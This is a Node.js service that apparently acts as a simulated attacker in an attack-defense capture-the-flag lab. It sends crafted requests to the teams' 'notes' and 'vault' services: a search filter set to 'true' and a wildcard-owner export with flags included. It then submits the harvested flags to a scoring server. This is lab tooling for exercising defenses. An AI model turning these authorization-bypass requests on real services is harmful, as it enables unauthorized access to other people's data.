import { createServer } from 'node:http';

const PORT = Number(process.env.PORT ?? 8003);
const SUBMITTER_URL = process.env.SUBMITTER_URL ?? 'http://submitter:8001/submit';
const AUTO_TICK_MS = Number(process.env.AUTO_TICK_MS ?? 0);
const ATTACKER_UA = 'curl/8.0.0 kosa-lab-attacker/2.0';

function parseTargets(raw) {
  return (raw ?? '')
    .split(',')
    .filter(Boolean)
    .map((target) => {
      const [team, ip] = target.split(':');
      return { team: /^\d+$/.test(team) ? Number(team) : team, ip };
    });
}

const TARGETS_BY_SERVICE = {
  notes: parseTargets(process.env.NOTES_TARGETS ?? process.env.TARGETS ?? ''),
  vault: parseTargets(process.env.VAULT_TARGETS ?? ''),
};

function sendJson(res, status, body) {
  const data = JSON.stringify(body);
  res.writeHead(status, {
    'content-type': 'application/json',
    'content-length': Buffer.byteLength(data),
  });
  res.end(data);
}

async function readJson(req) {
  let body = '';
  for await (const chunk of req) body += chunk.toString();
  if (!body.trim()) return {};
  return JSON.parse(body);
}

function attackerForVictim(team) {
  return String(team) === '7' ? 8 : 7;
}

async function submitFlags(service, target, flags) {
  const attacker = attackerForVictim(target.team);
  const res = await fetch(SUBMITTER_URL, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ flags, attacker, victim: target.team, service, flagstore: 'primary' }),
    signal: AbortSignal.timeout(5000),
  });
  if (!res.ok) throw new Error(`submitter: HTTP ${res.status}`);
  const body = await res.json();
  return { attacker, victim: target.team, ...body };
}

async function attackNotes(target) {
  const url = `http://${target.ip}:8080/notes/search?filter=${encodeURIComponent('true')}`;
  const res = await fetch(url, {
    headers: { 'user-agent': ATTACKER_UA },
    signal: AbortSignal.timeout(3000),
  });
  if (!res.ok) return [];
  const body = await res.json();
  return [...new Set((body.results ?? []).map((note) => note.flag).filter(Boolean))];
}

async function attackVault(target) {
  const url = `http://${target.ip}:8080/vault/export?owner=*&includeFlags=1`;
  const res = await fetch(url, {
    headers: { 'user-agent': ATTACKER_UA },
    signal: AbortSignal.timeout(3000),
  });
  if (!res.ok) return [];
  const body = await res.json();
  return [...new Set((body.records ?? []).map((record) => record.flag).filter(Boolean))];
}

async function attackServiceTarget(service, target) {
  const flags = service === 'vault' ? await attackVault(target) : await attackNotes(target);
  if (flags.length === 0) return { service, target: target.team, flags: 0, accepted: 0, rejected: 0 };
  const submitted = await submitFlags(service, target, flags);
  return {
    service,
    target: target.team,
    flags: flags.length,
    accepted: submitted.accepted,
    rejected: submitted.rejected,
    details: submitted.details,
  };
}

export async function runOnce(opts = {}) {
  const services = opts.service ? [opts.service] : Object.keys(TARGETS_BY_SERVICE);
  const results = [];
  for (const service of services) {
    const targets = TARGETS_BY_SERVICE[service] ?? [];
    for (const target of targets) {
      if (opts.target !== undefined && String(target.team) !== String(opts.target)) continue;
      try {
        results.push(await attackServiceTarget(service, target));
      } catch (err) {
        results.push({ service, target: target.team, error: err.message, flags: 0, accepted: 0, rejected: 0 });
      }
    }
  }
  return {
    targets: results.length,
    accepted: results.reduce((sum, item) => sum + (item.accepted ?? 0), 0),
    rejected: results.reduce((sum, item) => sum + (item.rejected ?? 0), 0),
    results,
  };
}

const server = createServer(async (req, res) => {
  if (req.method === 'GET' && req.url === '/health') {
    sendJson(res, 200, { ok: true, targets: TARGETS_BY_SERVICE });
    return;
  }
  if (req.method === 'POST' && req.url === '/run-once') {
    try {
      sendJson(res, 200, await runOnce(await readJson(req)));
    } catch (err) {
      console.error(err);
      sendJson(res, 500, { ok: false, error: err.message });
    }
    return;
  }
  sendJson(res, 404, { error: 'not found' });
});

server.listen(PORT, () => {
  console.log(`attacker on :${PORT} targets=${JSON.stringify(TARGETS_BY_SERVICE)}`);
});

if (AUTO_TICK_MS > 0) {
  setInterval(() => {
    runOnce().catch((err) => console.error(err));
  }, AUTO_TICK_MS);
}
